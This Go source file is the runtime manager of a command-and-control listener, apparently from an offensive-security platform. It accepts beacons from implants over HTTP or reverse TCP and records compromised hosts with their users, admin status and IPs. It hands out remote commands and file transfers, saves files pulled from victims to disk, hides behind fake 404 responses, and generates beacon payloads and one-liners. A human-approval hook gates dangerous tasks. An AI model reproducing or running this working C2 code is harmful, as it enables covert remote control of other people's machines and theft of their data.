// Manager 是 C2 监听器的运行时：启动/停止监听、beacon 心跳调度、任务领取与
// 结果回收、会话存活判定、payload 生成。所有外部暴露面（监听端口、goroutine、
// 会话状态）都在这里登记与回收。
package c2

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
	"unicode/utf8"

	"github.com/Autumn-27/artex/config"
	"github.com/Autumn-27/artex/db"
)

// Store 是 Manager 依赖的持久层（*db.C2Store 满足；测试可注入 fake）。
type Store interface {
	GetListener(ctx context.Context, id int64) (*db.C2Listener, error)
	SetListenerStatus(ctx context.Context, id int64, status, lastErr string, started bool) error
	UpsertC2Session(ctx context.Context, in *db.C2Session) (*db.C2Session, bool, error)
	ListC2Sessions(ctx context.Context, listenerID int64, status string) ([]*db.C2Session, error)
	GetC2Session(ctx context.Context, id int64) (*db.C2Session, error)
	GetC2Task(ctx context.Context, id int64) (*db.C2Task, error)
	SetC2SessionStatus(ctx context.Context, id int64, status string) error
	ClaimC2Tasks(ctx context.Context, sessionID int64, n int) ([]*db.C2Task, error)
	CompleteC2Task(ctx context.Context, id int64, status, output, errMsg string) error
	AddC2Event(ctx context.Context, e *db.C2Event)
	AddC2File(ctx context.Context, f *db.C2File) error
}

// Manager 是 C2 监听器运行时。
type Manager struct {
	store  Store
	mu     sync.Mutex
	active map[int64]*activeListener
	ctx    context.Context
	// 审批钩子：危险任务在入库前先问一句；nil = 无人值守模式（拒绝危险任务）。
	approve func(ctx context.Context, listenerID, sessionID int64, taskType string, payload json.RawMessage) (bool, error)
	// downloadRoot 是 download 任务结果的落盘根目录。
	downloadRoot string
}

type activeListener struct {
	rec    *db.C2Listener
	env    *Envelope
	stop   context.CancelFunc
	server *http.Server
	ln     net.Listener
	done   chan struct{} // TCP accept 循环退出
}

func NewManager(ctx context.Context, store Store) *Manager {
	return &Manager{store: store, ctx: ctx, active: map[int64]*activeListener{}}
}

// SetApprover 安装危险任务审批钩子。nil = 无人值守模式：危险任务直接拒绝。
func (m *Manager) SetApprover(fn func(ctx context.Context, listenerID, sessionID int64, taskType string, payload json.RawMessage) (bool, error)) {
	m.approve = fn
}

// ApproveTask 判断一条任务是否允许下发。危险类型必须经审批钩子放行；
// 非危险类型直接放行。审批失败/拒绝都返回错误（调用方把任务标 blocked）。
func (m *Manager) ApproveTask(ctx context.Context, session *db.C2Session, taskType string, payload json.RawMessage) error {
	if !TaskNeedsApproval(taskType) {
		return nil
	}
	if m.approve == nil {
		return fmt.Errorf("危险任务 %q 需要人工审批，但当前没有可用的审批通道（已拒绝）", taskType)
	}
	ok, err := m.approve(ctx, session.ListenerID, session.ID, taskType, payload)
	if err != nil {
		return fmt.Errorf("审批失败: %w", err)
	}
	if !ok {
		return fmt.Errorf("审批未通过（用户拒绝或超时）")
	}
	return nil
}

// ActiveIDs 返回运行中的监听器。
func (m *Manager) ActiveIDs() []int64 {
	m.mu.Lock()
	defer m.mu.Unlock()
	out := make([]int64, 0, len(m.active))
	for id := range m.active {
		out = append(out, id)
	}
	return out
}

// Start 启动一个监听器。
func (m *Manager) Start(ctx context.Context, id int64) error {
	m.mu.Lock()
	if _, ok := m.active[id]; ok {
		m.mu.Unlock()
		return fmt.Errorf("监听器 #%d 已在运行", id)
	}
	m.mu.Unlock()

	rec, err := m.store.GetListener(ctx, id)
	if err != nil {
		return err
	}
	if rec == nil {
		return fmt.Errorf("监听器 #%d 不存在", id)
	}
	env, err := ParseKey(rec.EncryptionKey)
	if err != nil {
		_ = m.store.SetListenerStatus(ctx, id, db.C2ListenerError, err.Error(), false)
		return err
	}

	lctx, cancel := context.WithCancel(m.ctx)
	al := &activeListener{rec: rec, env: env, stop: cancel, done: make(chan struct{})}
	switch rec.Kind {
	case db.C2KindHTTPBeacon:
		mux := http.NewServeMux()
		path := rec.Path
		if !strings.HasPrefix(path, "/") {
			path = "/" + path
		}
		mux.HandleFunc(path, m.httpBeaconHandler(al))
		srv := &http.Server{
			Addr:              fmt.Sprintf("%s:%d", rec.BindHost, rec.BindPort),
			Handler:           mux,
			ReadHeaderTimeout: 10 * time.Second,
			ReadTimeout:       30 * time.Second,
			WriteTimeout:      30 * time.Second,
			IdleTimeout:       60 * time.Second,
		}
		ln, err := net.Listen("tcp", srv.Addr)
		if err != nil {
			cancel()
			_ = m.store.SetListenerStatus(ctx, id, db.C2ListenerError, "端口监听失败: "+err.Error(), false)
			return fmt.Errorf("端口监听失败: %w", err)
		}
		al.server, al.ln = srv, ln
		go func() {
			if err := srv.Serve(ln); err != nil && !errors.Is(err, http.ErrServerClosed) {
				log.Printf("[c2] 监听器 #%d HTTP serve 退出: %v", id, err)
			}
		}()
		go func() {
			<-lctx.Done()
			sctx, scancel := context.WithTimeout(context.Background(), 5*time.Second)
			_ = srv.Shutdown(sctx)
			scancel()
			close(al.done)
		}()
	case db.C2KindTCPReverse:
		ln, err := net.Listen("tcp", fmt.Sprintf("%s:%d", rec.BindHost, rec.BindPort))
		if err != nil {
			cancel()
			_ = m.store.SetListenerStatus(ctx, id, db.C2ListenerError, "端口监听失败: "+err.Error(), false)
			return fmt.Errorf("端口监听失败: %w", err)
		}
		al.ln = ln
		go m.acceptLoop(lctx, al)
	default:
		cancel()
		return fmt.Errorf("未知监听器类型 %q", rec.Kind)
	}

	m.mu.Lock()
	m.active[id] = al
	m.mu.Unlock()
	if err := m.store.SetListenerStatus(ctx, id, db.C2ListenerRunning, "", true); err != nil {
		log.Printf("[c2] 监听器 #%d 状态落库失败: %v", id, err)
	}
	m.store.AddC2Event(context.Background(), &db.C2Event{
		Level: "info", Category: "listener", ListenerID: id,
		Message: fmt.Sprintf("监听器 %s 已启动 %s:%d", rec.Name, rec.BindHost, rec.BindPort),
	})
	return nil
}

// Stop 停止监听器。
func (m *Manager) Stop(ctx context.Context, id int64) error {
	m.mu.Lock()
	al := m.active[id]
	delete(m.active, id)
	m.mu.Unlock()
	if al == nil {
		_ = m.store.SetListenerStatus(ctx, id, db.C2ListenerStopped, "", false)
		return nil
	}
	al.stop()
	if al.ln != nil {
		_ = al.ln.Close()
	}
	select {
	case <-al.done:
	case <-time.After(5 * time.Second):
	}
	_ = m.store.SetListenerStatus(ctx, id, db.C2ListenerStopped, "", false)
	m.store.AddC2Event(context.Background(), &db.C2Event{
		Level: "info", Category: "listener", ListenerID: id, Message: "监听器已停止",
	})
	return nil
}

// SweepStaleSessions 把超过 staleAfter 没心跳的会话标 dead 并写事件。
// 由服务端定时器调用；只动 active 会话，避免反复刷dead。
func (m *Manager) SweepStaleSessions(ctx context.Context, staleAfter time.Duration) int {
	if staleAfter <= 0 {
		staleAfter = 3 * time.Minute
	}
	ss, err := m.store.ListC2Sessions(ctx, 0, db.C2SessionActive)
	if err != nil {
		log.Printf("[c2] 会话巡检读取失败: %v", err)
		return 0
	}
	n := 0
	cutoff := time.Now().Add(-staleAfter)
	for _, s := range ss {
		if s.LastCheckIn.Before(cutoff) {
			if err := m.store.SetC2SessionStatus(ctx, s.ID, db.C2SessionDead); err == nil {
				n++
				m.store.AddC2Event(context.Background(), &db.C2Event{
					Level: "warn", Category: "session", ListenerID: s.ListenerID, SessionID: s.ID,
					Message: fmt.Sprintf("会话心跳超时，标记为失联：%s", s.Hostname),
				})
			}
		}
	}
	return n
}

// StopAll 进程退出/测试清理。
func (m *Manager) StopAll() {
	m.mu.Lock()
	ids := make([]int64, 0, len(m.active))
	for id := range m.active {
		ids = append(ids, id)
	}
	m.mu.Unlock()
	for _, id := range ids {
		_ = m.Stop(context.Background(), id)
	}
}

// Recover 启动时把上期 running 的监听器标 stopped（端口不会自动重绑，
// 需要用户显式启动——避免重启后外部暴露面静默复活）。
func (m *Manager) Recover(ctx context.Context, recs []*db.C2Listener) {
	for _, r := range recs {
		if r.Status == db.C2ListenerRunning || r.Status == db.C2ListenerError {
			_ = m.store.SetListenerStatus(ctx, r.ID, db.C2ListenerStopped, r.LastError, false)
		}
	}
}

// ---------------- HTTP beacon ----------------

func (m *Manager) httpBeaconHandler(al *activeListener) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		// 伪装：非 POST、错误 token、解密失败一律 404，与普通静态资源不存在一致。
		if r.Method != http.MethodPost {
			http.NotFound(w, r)
			return
		}
		tok := r.Header.Get("X-Implant-Token")
		if !TokenEqual(tok, al.rec.ImplantToken) {
			http.NotFound(w, r)
			return
		}
		var body struct {
			D string `json:"d"`
		}
		if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, 8<<20)).Decode(&body); err != nil || body.D == "" {
			http.NotFound(w, r)
			return
		}
		plain, used, err := al.env.OpenWithMode(body.D, al.rec.Envelope)
		if err != nil {
			http.NotFound(w, r)
			return
		}
		msg, err := DecodeMessage(plain)
		if err != nil {
			http.NotFound(w, r)
			return
		}
		resp, err := m.handleMessage(r.Context(), al, msg, r.RemoteAddr, r.UserAgent())
		if err != nil {
			http.NotFound(w, r)
			return
		}
		enc, _, err := al.env.Seal(resp, used)
		if err != nil {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]string{"d": enc})
	}
}

// ---------------- TCP reverse ----------------

func (m *Manager) acceptLoop(ctx context.Context, al *activeListener) {
	defer close(al.done)
	for {
		conn, err := al.ln.Accept()
		if err != nil {
			select {
			case <-ctx.Done():
				return
			default:
			}
			if ne, ok := err.(net.Error); ok && ne.Timeout() {
				continue
			}
			log.Printf("[c2] 监听器 #%d accept 失败: %v", al.rec.ID, err)
			return
		}
		go m.serveConn(ctx, al, conn)
	}
}

func (m *Manager) serveConn(ctx context.Context, al *activeListener, conn net.Conn) {
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(60 * time.Second))
	first, err := ReadFrame(conn)
	if err != nil {
		return
	}
	var env struct {
		D string `json:"d"`
	}
	if err := json.Unmarshal(first, &env); err != nil || env.D == "" {
		return
	}
	plain, used, err := al.env.OpenWithMode(env.D, al.rec.Envelope)
	if err != nil {
		return
	}
	msg, err := DecodeMessage(plain)
	if err != nil {
		return
	}
	// TCP 首帧必须是 checkin（带 token）；之后同连接上继续收 result。
	if msg.Type != TypeCheckin || !TokenEqual(msg.Token, al.rec.ImplantToken) {
		return
	}
	// 保持长连接：先回 beacon（含任务），之后循环读 result 帧。
	for {
		resp, err := m.handleMessage(ctx, al, msg, conn.RemoteAddr().String(), "tcp")
		if err != nil {
			return
		}
		enc, _, err := al.env.Seal(resp, used)
		if err != nil {
			return
		}
		frame, _ := json.Marshal(map[string]string{"d": enc})
		if err := WriteFrame(conn, frame); err != nil {
			return
		}
		_ = conn.SetDeadline(time.Now().Add(2 * time.Minute))
		next, err := ReadFrame(conn)
		if err != nil {
			return
		}
		var nx struct {
			D string `json:"d"`
		}
		if err := json.Unmarshal(next, &nx); err != nil || nx.D == "" {
			return
		}
		p, u2, err := al.env.OpenWithMode(nx.D, al.rec.Envelope)
		if err != nil {
			return
		}
		used = u2
		msg, err = DecodeMessage(p)
		if err != nil {
			return
		}
	}
}

// ---------------- 心跳处理 ----------------

// handleMessage 是两种传输共用的业务入口。返回要回给 beacon 的明文消息。
func (m *Manager) handleMessage(ctx context.Context, al *activeListener, msg *Message, remote, ua string) ([]byte, error) {
	switch msg.Type {
	case TypeCheckin:
		if msg.Implant == nil {
			return nil, fmt.Errorf("checkin 缺少 implant")
		}
		if msg.Implant.UUID == "" {
			return nil, fmt.Errorf("checkin 缺少 uuid")
		}
		in := &db.C2Session{
			ListenerID: al.rec.ID, ImplantUUID: msg.Implant.UUID,
			Hostname: msg.Implant.Hostname, Username: msg.Implant.Username,
			OS: msg.Implant.OS, Arch: msg.Implant.Arch, PID: msg.Implant.PID,
			ProcessName: msg.Implant.ProcessName, IsAdmin: msg.Implant.IsAdmin,
			InternalIP: msg.Implant.InternalIP, ExternalIP: remoteIP(remote),
			UserAgent: ua, SleepSeconds: msg.Implant.SleepSecs,
		}
		sess, created, err := m.store.UpsertC2Session(ctx, in)
		if err != nil {
			return nil, err
		}
		if created {
			level := "info"
			msgTxt := fmt.Sprintf("新会话上线：%s (%s/%s) %s", sess.Hostname, sess.OS, sess.Arch, sess.ExternalIP)
			if sess.IsAdmin {
				level, msgTxt = "warn", msgTxt+" · 管理员权限"
			}
			m.store.AddC2Event(context.Background(), &db.C2Event{
				Level: level, Category: "session", ListenerID: al.rec.ID, SessionID: sess.ID, Message: msgTxt,
			})
		}
		return m.beaconReply(ctx, al, sess.ID)

	case TypeBeacon, TypeResult:
		// 已知会话的后续心跳/结果。必须带 session_id，且必须属于本监听器——
		// 否则一个监听器上的 beacon 能领走另一个监听器会话的任务。
		sid := msg.SessionID
		if sid <= 0 {
			return nil, fmt.Errorf("缺少 session_id")
		}
		sess, err := m.store.GetC2Session(ctx, sid)
		if err != nil || sess == nil || sess.ListenerID != al.rec.ID {
			return nil, fmt.Errorf("未知会话")
		}
		if msg.Type == TypeResult {
			m.ApplyResults(ctx, sess, msg.Results)
		}
		return m.beaconReply(ctx, al, sid)
	}
	return nil, fmt.Errorf("未知消息类型 %q", msg.Type)
}

func (m *Manager) beaconReply(ctx context.Context, al *activeListener, sessionID int64) ([]byte, error) {
	tasks, err := m.store.ClaimC2Tasks(ctx, sessionID, MaxTasksPerBeacon)
	if err != nil {
		return nil, err
	}
	out := &Message{Type: TypeBeacon, SessionID: sessionID}
	for _, t := range tasks {
		tm := TaskMsg{ID: t.ID, Type: t.TaskType}
		var p map[string]any
		_ = json.Unmarshal(t.Payload, &p)
		if v, ok := p["command"].(string); ok {
			tm.Command = v
		}
		if v, ok := p["path"].(string); ok {
			tm.Path = v
		}
		if v, ok := p["data"].(string); ok {
			tm.Data = v
		}
		if v, ok := p["seconds"].(float64); ok {
			tm.Arg = int(v)
		}
		out.Tasks = append(out.Tasks, tm)
	}
	return EncodeMessage(out)
}

// ---------------- payload ----------------

// BuildPayload 生成 beacon 脚本与 oneliner。只做文本，不编译。
func BuildPayload(rec *db.C2Listener, rawKey string, osHint string) (script string, oneliner string, err error) {
	host := rec.BindHost
	if host == "0.0.0.0" || host == "::" || host == "" {
		host = "<平台回连地址>"
	}
	switch rec.Kind {
	case db.C2KindHTTPBeacon:
		url := fmt.Sprintf("http://%s:%d%s", host, rec.BindPort, rec.Path)
		return buildHTTPPayload(url, rec.ImplantToken, rawKey, osHint)
	case db.C2KindTCPReverse:
		addr := fmt.Sprintf("%s:%d", host, rec.BindPort)
		return buildTCPPayload(addr, rec.ImplantToken, rawKey, osHint)
	}
	return "", "", fmt.Errorf("未知监听器类型")
}

func randomUUID() string {
	var b [16]byte
	_, _ = rand.Read(b[:])
	b[6] = (b[6] & 0x0f) | 0x40
	b[8] = (b[8] & 0x3f) | 0x80
	s := hex.EncodeToString(b[:])
	return s[0:8] + "-" + s[8:12] + "-" + s[12:16] + "-" + s[16:20] + "-" + s[20:]
}

// implantInit 生成嵌入 beacon 的初始化参数（JSON）。
func implantInit(token, keyB64, uuid string) string {
	b, _ := json.Marshal(map[string]string{
		"token": token, "key": keyB64, "uuid": uuid,
	})
	return base64.StdEncoding.EncodeToString(b)
}

func remoteIP(remote string) string {
	h, _, err := net.SplitHostPort(remote)
	if err != nil {
		return remote
	}
	return h
}

// MaxResultBytes 是单条任务结果入库上限。目标机 `type huge.log` 之类的命令
// 一次能吐几百 MB；不截断会撑爆 c2_tasks、拖慢列表，也会重演日志爆库的老问题。
// 256KB 足够覆盖命令回显；更多内容让 agent 用下载任务取。
const MaxResultBytes = 256 << 10

// ClampResultText 按字节截断结果并追加说明（按 UTF-8 边界切，避免半个汉字）。
func ClampResultText(s string) string {
	if len(s) <= MaxResultBytes {
		return s
	}
	cut := MaxResultBytes
	for cut > 0 && !utf8.RuneStart(s[cut]) {
		cut--
	}
	return s[:cut] + fmt.Sprintf("\n\n... [结果过长已截断：原始 %d 字节，仅保留前 %d 字节；完整内容请用 download 任务取]",
		len(s), cut)
}

// recordFileResult 在 upload/download 任务完成时登记一条文件记录（审计用）。
// upload：beacon 回 "uploaded"；download：回 base64 内容，由平台落盘后记路径。
func (m *Manager) recordFileResult(ctx context.Context, sess *db.C2Session, rr ResultMsg) {
	if sess == nil || rr.ID <= 0 {
		return
	}
	t, err := m.store.GetC2Task(ctx, rr.ID)
	if err != nil || t == nil {
		return
	}
	if t.TaskType != "upload" && t.TaskType != "download" {
		return
	}
	var p struct {
		Path string `json:"path"`
		Data string `json:"data"`
	}
	_ = json.Unmarshal(t.Payload, &p)
	f := &db.C2File{SessionID: sess.ID, TaskID: t.ID, Direction: t.TaskType, RemotePath: p.Path}
	if t.TaskType == "upload" {
		if data, derr := base64.StdEncoding.DecodeString(p.Data); derr == nil {
			f.SizeBytes = int64(len(data))
			f.SHA256 = sha256Hex(data)
		}
		if strings.TrimSpace(rr.Error) != "" {
			return // 失败的上传不登记
		}
	} else {
		if strings.TrimSpace(rr.Error) != "" {
			return
		}
		data, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(rr.Output))
		if derr != nil {
			return
		}
		f.SizeBytes = int64(len(data))
		f.SHA256 = sha256Hex(data)
		// 落盘到 data/c2/downloads/<session>/<task>-<basename>，供页面/审计取回。
		dir := filepath.Join(m.downloadDir(), fmt.Sprintf("%d", sess.ID))
		if err := os.MkdirAll(dir, 0o700); err == nil {
			name := fmt.Sprintf("%d-%s", t.ID, filepath.Base(strings.TrimSpace(p.Path)))
			if name == fmt.Sprintf("%d-%s", t.ID, ".") || name == fmt.Sprintf("%d-", t.ID) {
				name = fmt.Sprintf("%d-download.bin", t.ID)
			}
			local := filepath.Join(dir, name)
			if err := os.WriteFile(local, data, 0o600); err == nil {
				f.LocalPath = local
			}
		}
	}
	if err := m.store.AddC2File(ctx, f); err != nil {
		log.Printf("[c2] 文件记录写入失败 task=%d: %v", t.ID, err)
	}
}

// ApplyResults 把 beacon 回传的任务结果落库：截断超长输出、更新任务状态、
// 登记 upload/download 的文件记录。HTTP 与 TCP 两条链路共用。
func (m *Manager) ApplyResults(ctx context.Context, sess *db.C2Session, results []ResultMsg) {
	for _, rr := range results {
		status := rr.Status
		if status == "" {
			status = db.C2TaskSuccess
			if rr.Error != "" {
				status = db.C2TaskFailed
			}
		}
		out := ClampResultText(rr.Output)
		if err := m.store.CompleteC2Task(ctx, rr.ID, status, out, rr.Error); err != nil {
			log.Printf("[c2] 任务 #%d 结果落库失败: %v", rr.ID, err)
			continue
		}
		m.recordFileResult(ctx, sess, rr)
	}
}

// SetDownloadDir 设置下载落盘根目录（server 启动时注入 data/c2/downloads）。
func (m *Manager) SetDownloadDir(dir string) { m.downloadRoot = dir }

func (m *Manager) downloadDir() string {
	if m.downloadRoot != "" {
		return m.downloadRoot
	}
	// 落包内 data/tmp，别用 os.TempDir()：异常环境下它会退化成盘根（C:\）。
	return filepath.Join(config.TempDir(), "artex-c2-downloads")
}
